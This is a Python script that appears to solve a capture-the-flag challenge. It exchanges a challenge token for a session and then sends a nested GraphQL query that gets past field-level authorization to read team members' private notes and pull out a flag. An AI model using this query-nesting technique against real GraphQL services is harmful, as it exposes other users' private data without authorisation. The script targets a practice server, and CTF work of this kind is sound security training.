#!/usr/bin/env python3
"""Exploit the nested GraphQL field authorization flaw in Shape of Query."""

from __future__ import annotations

import argparse
import re

import requests


BASE = "https://shape-of-query.pointeroverflowctf.com"
QUERY = """{ me { team { members { id username role privateNotes } } } }"""


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("token", help="fresh SHAPE1 token from the challenge page")
    args = parser.parse_args()
    with requests.Session() as session:
        exchange = session.post(f"{BASE}/session/exchange", json={"token": args.token}, timeout=15)
        exchange.raise_for_status()
        if not exchange.json().get("ok"):
            raise RuntimeError("token exchange was rejected")
        response = session.post(f"{BASE}/graphql", json={"query": QUERY}, timeout=15)
        response.raise_for_status()
        notes = response.json()["data"]["me"]["team"]["members"]
    for member in notes:
        note = member.get("privateNotes") or ""
        match = re.search(r"POCTF\{[^}]+\}", note)
        if match:
            print(f"[+] FLAG: {match.group(0)}")
            return
    raise RuntimeError("no flag marker appeared in team members' private notes")


if __name__ == "__main__":
    main()
